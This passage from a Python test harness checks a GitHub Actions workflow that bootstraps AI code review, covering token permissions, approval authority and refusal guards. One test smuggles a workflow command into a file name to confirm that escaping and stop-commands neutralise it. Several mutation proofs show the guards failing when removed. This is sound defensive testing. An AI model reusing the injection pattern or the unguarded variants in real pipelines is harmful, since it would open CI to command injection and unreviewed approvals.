        report(result.returncode == 0 and outputs.get("eligible") == "false" and reason in result.stdout,
               f"{name} ({reason})", result)
        if mutation is None:
            return
        text = mutated(*mutation)
        if text is None:
            report(False, f"mutation for '{name}' no longer applies exactly once")
            return
        mutant = Harness(text)
        report(mutant.eligible(consumer), f"mutation proof: removing the guard admits '{name}'", mutant.last)

    def generated_artifacts(harness: Harness) -> None:
        rendered = subprocess.run(["bash", "-c", harness.steps["bootstrap"]["run"].split("eligible=false", 1)[0]],
                                  env={**os.environ, "RUNNER_TEMP": str(harness.tmp)}, capture_output=True)
        program = harness.tmp / "review-caller-bootstrap.py"
        for sha in (STALE, CONTRACT, FLOOR, "2d1ea177fdafe361f9369526cbab8bc05f9e476d", hashlib.sha1(b"drift").hexdigest()):
            arm_bytes = subprocess.run(["python3", "-I", str(program), "render-caller", sha], capture_output=True).stdout
            report(rendered.returncode == 0 and arm_bytes == generate_caller(sha),
                   f"the arm's embedded caller template matches the canonical generator at {sha[:8]}")
        def rendered_bytes(args: list[str]) -> bytes:
            return subprocess.run(["python3", "-I", str(program), *args], capture_output=True).stdout
        for epoch, revision in (("precomposed", STALE), ("composed", GATE_COMPOSED), ("guarded", None)):
            expected = run_generator(revision, "gen-gate-rearm-caller.sh", [CONTRACT])
            report(rendered.returncode == 0 and rendered_bytes(["render-gate", epoch, CONTRACT]) == expected,
                   f"the embedded gate re-arm template matches the {epoch} generator")
        for epoch, revision in (("lifecycle", STALE), ("label", None)):
            expected = run_generator(revision, "gen-ai-review-label-rearm-caller.sh", [CONTRACT])
            report(rendered.returncode == 0 and rendered_bytes(["render-label", epoch, CONTRACT]) == expected,
                   f"the embedded label re-arm template matches the {epoch} generator")
        privileged_args = [CONTRACT, CHECKS, '["self-hosted"]']
        report(rendered.returncode == 0 and rendered_bytes(["render-privileged", "statuses", *privileged_args])
               == run_generator(None, "gen-privileged-merge-caller.sh", privileged_args),
               "the embedded statuses-epoch privileged merge template matches the generator")
        report(rendered.returncode == 0 and rendered_bytes(["render-privileged", "base", *privileged_args])
               == run_generator(STALE, "gen-privileged-merge-caller.sh", [STALE, CHECKS, '["self-hosted"]']).replace(STALE.encode(), CONTRACT.encode()),
               "the embedded base-epoch privileged merge template matches the stale-pin generator")
        retry_args = [CONTRACT, "--retry", '["My CI"]', CHECKS]
        report(rendered.returncode == 0 and rendered_bytes(["render-retry", "statuses", CONTRACT, '["My CI"]', CHECKS])
               == run_generator(None, "gen-privileged-merge-caller.sh", retry_args),
               "the embedded statuses-epoch promotion retry template matches the generator")
        report(rendered.returncode == 0 and rendered_bytes(["render-retry", "base", CONTRACT, '["My CI"]', CHECKS])
               == run_generator(STALE, "gen-privileged-merge-caller.sh", [STALE, "--retry", '["My CI"]', CHECKS]).replace(STALE.encode(), CONTRACT.encode()),
               "the embedded base-epoch promotion retry template matches the stale-pin generator")
        for bad in (("2026-02-30", "1696", STALE, CONTRACT), ("2026-10-13", "ABCDEF", STALE, CONTRACT),
                    ("2026-10-13", "0", STALE, CONTRACT), ("2026-10-13", "1696", STALE, STALE)):
            generated = subprocess.run(["bash", str(FRAGMENT_GENERATOR), *bad], capture_output=True)
            report(generated.returncode == 2 and not generated.stdout,
                   f"the fragment generator refuses {bad[0]} {bad[1]} {bad[2][:8]}..{bad[3][:8]}")
        validate_root = harness.tmp / "changelog-repo"
        (validate_root / "NEXT").mkdir(parents=True)
        for identity in ("20261013T120000Z", "1696", "a49c6d20f3"):
            path, content = fragment("2026-10-13", identity)
            (validate_root / path).write_bytes(content)
        validated = subprocess.run(["python3", str(ROOT / "scripts/changelog.py"), "validate", "--repo-root", str(validate_root)],
                                   capture_output=True, text=True)
        report(validated.returncode == 0, "every generated bootstrap fragment satisfies the canonical changelog contract")

    def step_wiring(harness: Harness) -> None:
        steps = harness.steps
        dispatch = steps.get("dispatch", {})
        report(
            dispatch.get("if") == "steps.arm.outputs.check_id != '' && steps.bootstrap.outputs.eligible != 'true'",
            "an eligible bootstrap never dispatches the stale default-branch review",
        )
        report(
            steps["bootstrap"].get("if") == "steps.arm.outputs.check_id != '' && steps.arm.outputs.explicit_rereview != 'true' && steps.arm.outputs.explicit_ai_review != 'true'",
            "explicit paid-review labels always take the ordinary dispatch",
        )
        report(
            steps["bootstrap-app-token"].get("if") == "steps.bootstrap.outputs.eligible == 'true'"
            and steps["bootstrap-complete"].get("if") == "steps.bootstrap.outputs.eligible == 'true'"
            and steps["bootstrap-app-token"]["with"]["permission-pull-requests"] == "write"
            and steps["bootstrap-app-token"]["with"]["permission-contents"] == "read"
            and set(k for k in steps["bootstrap-app-token"]["with"] if k.startswith("permission-")) == {"permission-pull-requests", "permission-contents"},
            "the App token is minted only for a proven bootstrap and only with review permissions",
        )
        order = list(steps)
        report(order.index("receipt") < order.index("bootstrap") < order.index("bootstrap-app-token")
               < order.index("bootstrap-complete") < order.index("dispatch"),
               "the bootstrap runs after receipt publication and before the ordinary dispatch")

    def approval_authority(harness: Harness) -> None:
        result, _, calls = harness.complete(Consumer())
        approvals = [c for c in calls if c["args"][:4] == ["api", "--method", "POST", f"repos/{TARGET_REPO}/pulls/{PR_NUMBER}/reviews"]]
        patches = [c for c in calls if c["args"][:4] == ["api", "--method", "PATCH", f"repos/{TARGET_REPO}/check-runs/9001"]]
        report(
            result.returncode == 0
            and len(approvals) == 1 and approvals[0]["token"] == "app-token"
            and "event=APPROVE" in approvals[0]["args"] and f"commit_id={HEAD}" in approvals[0]["args"]
            and any(f"ai-review-bootstrap:{STALE}:{CONTRACT}" in arg for arg in approvals[0]["args"])
            and len(patches) == 1 and patches[0]["token"] == "actions-token"
            and "conclusion=success" in patches[0]["args"]
            and any(f"ai-review-authorized:v1:9001:{HEAD}:ai-approve" in arg for arg in patches[0]["args"])
            and not any("ai-review-authorized:v1:9001:" + HEAD + ":ai-merge" in arg for arg in patches[0]["args"])
            and not any("workflow" in c["args"] for c in calls),
            "ai-merge authority approves the exact head but records approval-only authority: no terminal promotion",
        )
        promoting = mutated('"<!-- ai-review-authorized:v1:$CHECK_ID:$EXPECTED_HEAD_SHA:ai-approve -->")"',
                            '"<!-- ai-review-authorized:v1:$CHECK_ID:$EXPECTED_HEAD_SHA:$authority -->")"')
        _, _, promoted = Harness(promoting).complete(Consumer()) if promoting else (None, None, [])
        report(promoting is not None and any(f"ai-review-authorized:v1:9001:{HEAD}:ai-merge" in arg
                                             for c in promoted for arg in c["args"]),
               "mutation proof: recording the receipt authority would grant terminal promotion")
        result, _, calls = harness.complete(Consumer(), authority="ai-approve")
        report(result.returncode == 0 and any("conclusion=success" in c["args"] for c in calls)
               and any(f"ai-review-authorized:v1:9001:{HEAD}:ai-approve" in arg for c in calls for arg in c["args"]),
               "ai-approve authority also persists the exact-head App approval")

    def neutral_without_approval(calls) -> bool:
        return (not any(c["args"][:3] == ["api", "--method", "POST"] for c in calls)
                and not any(c["token"] == "app-token" for c in calls)
                and any("conclusion=neutral" in c["args"] for c in calls)
                and not any("conclusion=success" in c["args"] for c in calls))

    completion_cases = [
        ("human authority completes neutrally without App approval", {"authority": "human"},
         neutral_without_approval,
         ('if [ "$authority" = ai-approve ] || [ "$authority" = ai-merge ]; then', "if true; then")),
        ("a legacy policy without authority defaults to the human path", {"authority": None},
         neutral_without_approval,
         ('(.authority // "human")', '(.authority // "ai-merge")')),
    ]

    def completion(harness: Harness, name: str, kwargs: dict, predicate, mutation: tuple[str, str]) -> None:
        result, _, calls = harness.complete(Consumer(), **kwargs)
        report(result.returncode == 0 and predicate(calls), name)
        text = mutated(*mutation)
        if text is None:
            report(False, f"mutation for '{name}' no longer applies exactly once")
            return
        result, _, calls = Harness(text).complete(Consumer(), **kwargs)
        # The mutant must reach the App approval the guard withholds, not merely fail.
        report(result.returncode == 0 and app_approved(calls), f"mutation proof: {name}", result)

    def app_approved(calls) -> bool:
        return (any(c["args"][:4] == ["api", "--method", "POST", f"repos/{TARGET_REPO}/pulls/{PR_NUMBER}/reviews"]
                    and c["token"] == "app-token" and "event=APPROVE" in c["args"] for c in calls)
                and any("conclusion=success" in c["args"] for c in calls))

    def refused(calls) -> bool:
        return not any(c["args"][:3] in (["api", "--method", "POST"], ["api", "--method", "PATCH"]) for c in calls)

    moved = Consumer()
    moved.head["README.md"] = b"# moved\n"
    completed_check = Consumer()
    completed_check.overrides[f"repos/{TARGET_REPO}/check-runs/9001"] = {
        **Consumer().routes()[f"repos/{TARGET_REPO}/check-runs/9001"], "status": "completed", "conclusion": "failure"}
    foreign_check = Consumer()
    foreign_check.overrides[f"repos/{TARGET_REPO}/check-runs/9001"] = {
        **Consumer().routes()[f"repos/{TARGET_REPO}/check-runs/9001"], "external_id": EXTERNAL_ID.replace(":7001:", ":7002:")}
    app_check = Consumer()
    app_check.overrides[f"repos/{TARGET_REPO}/check-runs/9001"] = {
        **Consumer().routes()[f"repos/{TARGET_REPO}/check-runs/9001"], "app": {"id": 4242, "slug": "verjson-ai-review"}}
    refusal_cases = [
        ("a bootstrap whose proof breaks before granting is refused", {"later": moved}, "::error::stale review caller bootstrap proof no longer holds",
         ('proof="$(GH_TOKEN="$ACTIONS_TOKEN" python3 -I "$RUNNER_TEMP/review-caller-bootstrap.py" 2>"$recheck_errors")" || {',
          'proof="$(printf \'{"stale_sha":"%s","contract_sha":"%s","head_sha":"%s"}\' "$STALE_SHA" "$CONTRACT_SHA" "$EXPECTED_HEAD_SHA")" || {')),
        ("a completion whose proof names other revisions is refused", {"STALE_SHA": "c" * 40}, "::error::stale review caller bootstrap proof changed",
         ("'.stale_sha == $stale and .contract_sha == $contract and .head_sha == $head' <<<\"$proof\" >/dev/null || {",
          "'true' <<<\"$proof\" >/dev/null || {")),
        ("an already completed check is never overwritten", {"later": completed_check}, "::error::authorization check is not this arm's in-progress exact-head check",
         ('.status == "in_progress" and .conclusion == null\n          \' <<<"$check"', 'true\n          \' <<<"$check"')),
        ("a check from another arm run is never completed", {"later": foreign_check}, "::error::authorization check is not this arm's in-progress exact-head check",
         ('.external_id == $external and .app.id == 15368 and .app.slug == "github-actions" and\n            .status',
          '.app.id == 15368 and .app.slug == "github-actions" and\n            .status')),
        ("a check owned by another App is never completed", {"later": app_check}, "::error::authorization check is not this arm's in-progress exact-head check",
         ('.app.id == 15368 and .app.slug == "github-actions" and\n            .status', 'true and\n            .status')),
        ("a minted App other than the authorization App is refused", {"MINTED_APP_SLUG": "other-app"}, "::error::minted App does not match the authorization App",
         ('[ -n "$APP_TOKEN" ] && [ "$MINTED_APP_SLUG" = "$APP_SLUG" ] || {', 'true || {')),
        ("an unproven classification is refused", {"BOOTSTRAP_ELIGIBLE": "false"}, "::error::stale review caller bootstrap was not proven",
         ('[ "$BOOTSTRAP_ELIGIBLE" = true ] || { echo "::error::stale review caller bootstrap was not proven"; exit 1; }', ':')),
        ("a forged receipt authority is refused", {"REVIEW_POLICY": policy("root")}, "::error::receipt authority is invalid", None),
        ("a missing App installation identity is refused", {"INSTALLATION_ID": ""}, "::error::bootstrap App installation identity is unavailable", None),
    ]

    def refusal(harness: Harness, name: str, overrides: dict, reason: str,
                mutation: tuple[str, str] | None) -> None:
        kwargs = dict(overrides)
        later = kwargs.pop("later", None)
        result, _, calls = harness.complete(Consumer(), later=later, **kwargs)
        report(result.returncode != 0 and refused(calls) and reason in result.stdout, name, result)
        if mutation is None:
            return
        text = mutated(*mutation)
        if text is None:
            report(False, f"mutation for '{name}' no longer applies exactly once")
            return
        result, _, calls = Harness(text).complete(Consumer(), later=later, **kwargs)
        # Without its guard the mutant must reach a write, not fail some other way.
        report(not refused(calls), f"mutation proof: {name}", result)

    def approval_withheld(calls) -> bool:
        return (any("conclusion=neutral" in c["args"] for c in calls)
                and not any("conclusion=success" in c["args"] for c in calls))

    approval_cases = [
        ("an approval by another identity never completes as success", {"REVIEW_LOGIN": "someone-else[bot]"},
         ("select(.state == \"APPROVED\" and .commit_id == $head and .user.login == $login and",
          "select(.state == \"APPROVED\" and .commit_id == $head and")),
        ("a failed approval request leaves only the human path", {"GH_FAIL": "POST repos/"}, None),
        ("an unreadable persisted approval leaves only the human path", {"GH_FAIL": "GET repos/Verjson/example/pulls/7/reviews/555"}, None),
    ]

    def approval(harness: Harness, name: str, overrides: dict, mutation: tuple[str, str] | None) -> None:
        result, _, calls = harness.complete(Consumer(), **overrides)
        report(result.returncode == 0 and approval_withheld(calls), name)
        if mutation is None:
            return
        text = mutated(*mutation)
        if text is None:
            report(False, f"mutation for '{name}' no longer applies exactly once")
            return
        result, _, calls = Harness(text).complete(Consumer(), **overrides)
        # Without its guard the mutant must complete as success, not fail some other way.
        report(result.returncode == 0 and any("conclusion=success" in c["args"] for c in calls),
               f"mutation proof: {name}", result)

    def unconfirmed_completion(harness: Harness) -> None:
        result, _, calls = harness.complete(Consumer(), GH_FAIL="PATCH repos/")
        report(result.returncode != 0 and "::error::authorization check completion request failed" in result.stdout,
               "an unconfirmed check completion fails the step for the terminalizer", result)

    def untrusted_paths(harness: Harness) -> None:
        injected = with_files(**{INJECTED_PATH: (None, b"export {};\n")})
        result, outputs = harness.run_step("bootstrap", injected)
        log = result.stdout + result.stderr
        report(result.returncode == 0 and outputs.get("eligible") == "false" and json.dumps(INJECTED_PATH) in log
               and not any(line.startswith("::warning") for line in log.splitlines()),
               "an untrusted path is reported JSON-escaped, never as a raw workflow command")
        report(json.dumps(INJECTED_PATH) in log and not live_commands(log),
               "classification output from untrusted paths runs inside stop-commands", result)
        harness.reset_state()
        result, _ = harness.run_step("bootstrap-complete", injected, {
            "EXPECTED_EXTERNAL_ID": EXTERNAL_ID, "REVIEW_POLICY": policy("ai-merge"), "BOOTSTRAP_ELIGIBLE": "true",
            "STALE_SHA": STALE, "CONTRACT_SHA": CONTRACT, "APP_TOKEN": "app-token", "APP_SLUG": "verjson-ai-review",
            "MINTED_APP_SLUG": "verjson-ai-review", "INSTALLATION_ID": "42", "GITHUB_RUN_ID": "7001"})
        log = result.stdout + result.stderr
        report(result.returncode != 0 and json.dumps(INJECTED_PATH) in log and not live_commands(
                   "\n".join(line for line in log.splitlines() if not line.startswith("::error::"))),
               "a failed re-proof reports untrusted paths only inside stop-commands")
        unescaped = mutated('require(match is not None, f"{shown(path)} is not the generated bootstrap changelog fragment")',
                            'require(match is not None, f"{path} is not the generated bootstrap changelog fragment")')
        if unescaped:
            result, _ = Harness(unescaped).run_step("bootstrap", injected)
            log = result.stdout + result.stderr
            report(any(line.startswith("::warning") for line in log.splitlines()) and not live_commands(log),
                   "mutation proof: without JSON escaping the command appears, still neutralized by stop-commands")
            unwrapped = unescaped.replace('echo "::stop-commands::$token"', ':', 1)
            result, _ = Harness(unwrapped).run_step("bootstrap", injected)
            report(any(line.startswith("::warning") for line in live_commands(result.stdout + result.stderr)),
                   "mutation proof: without either layer the injected command would run", result)
            completion_env = {
                "EXPECTED_EXTERNAL_ID": EXTERNAL_ID, "REVIEW_POLICY": policy("ai-merge"), "BOOTSTRAP_ELIGIBLE": "true",
                "STALE_SHA": STALE, "CONTRACT_SHA": CONTRACT, "APP_TOKEN": "app-token", "APP_SLUG": "verjson-ai-review",
                "MINTED_APP_SLUG": "verjson-ai-review", "INSTALLATION_ID": "42", "GITHUB_RUN_ID": "7001"}
            bare = Harness(unescaped)
            bare.run_step("bootstrap", injected)
            wrapped_completion, _ = bare.run_step("bootstrap-complete", injected, completion_env)
            bare.steps["bootstrap-complete"]["run"] = bare.steps["bootstrap-complete"]["run"].replace(
                'echo "::stop-commands::$token"', ':', 1)
            unwrapped_completion, _ = bare.run_step("bootstrap-complete", injected, completion_env)
            strip = lambda text: "\n".join(line for line in text.splitlines() if not line.startswith("::error::"))
            report(not live_commands(strip(wrapped_completion.stdout + wrapped_completion.stderr))
                   and any(line.startswith("::warning")
                           for line in live_commands(strip(unwrapped_completion.stdout + unwrapped_completion.stderr))),
                   "mutation proof: the completion step's stop-commands wrapper is load-bearing", unwrapped_completion)
        else:
            report(False, "mutation for the path escaping layer no longer applies")

    def terminalizer(harness: Harness) -> None:
        terminalizer = harness.steps.get("Complete the authorization when no review was dispatched", {})
        report(
            terminalizer.get("if") == "always() && steps.arm.outputs.check_id != '' && steps.dispatch.outcome != 'success' && steps.bootstrap-complete.outcome != 'success'",
            "a completed bootstrap owns its check and is never terminalized again",
        )
        harness.reset_state()
        result, _ = harness.run_step(
            "Complete the authorization when no review was dispatched", Consumer(),
            {"EXPECTED_EXTERNAL_ID": EXTERNAL_ID, "ARM_FAILURE_REASON": "", "AI_REVIEW_ENVIRONMENT": "ai-review-app",
             "BOOTSTRAP_ELIGIBLE": "true"},
        )
        patches = [c for c in harness.recorded() if c["args"][:3] == ["api", "--method", "PATCH"]]
        report(
            result.returncode == 0 and len(patches) == 1 and "conclusion=failure" in patches[0]["args"]
            and any(arg.startswith("output[summary]=The stale review caller bootstrap did not complete")
                    for arg in patches[0]["args"]),
            "a failed bootstrap terminalizes its check as a bootstrap failure, never as success",
        )

    # Every check below arranges its own consumer state, and each worker owns its
    # Harness, so the checks are independent and may run in any order.
    run_checks([
        outer_environment,
        accepted_bootstraps,
        ordinary_dispatch,
        *(functools.partial(ineligible, name=name, consumer=consumer, mutation=mutation)
          for name, consumer, mutation in ineligible_cases()),
        generated_artifacts,
        step_wiring,
        approval_authority,
        *(functools.partial(completion, name=name, kwargs=kwargs, predicate=predicate, mutation=mutation)
          for name, kwargs, predicate, mutation in completion_cases),
        *(functools.partial(refusal, name=name, overrides=overrides, reason=reason, mutation=mutation)
          for name, overrides, reason, mutation in refusal_cases),
        *(functools.partial(approval, name=name, overrides=overrides, mutation=mutation)
          for name, overrides, mutation in approval_cases),
        unconfirmed_completion,
        untrusted_paths,
        terminalizer,
    ])

    if failures:
        print(f"{failures} review caller bootstrap check(s) failed")
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
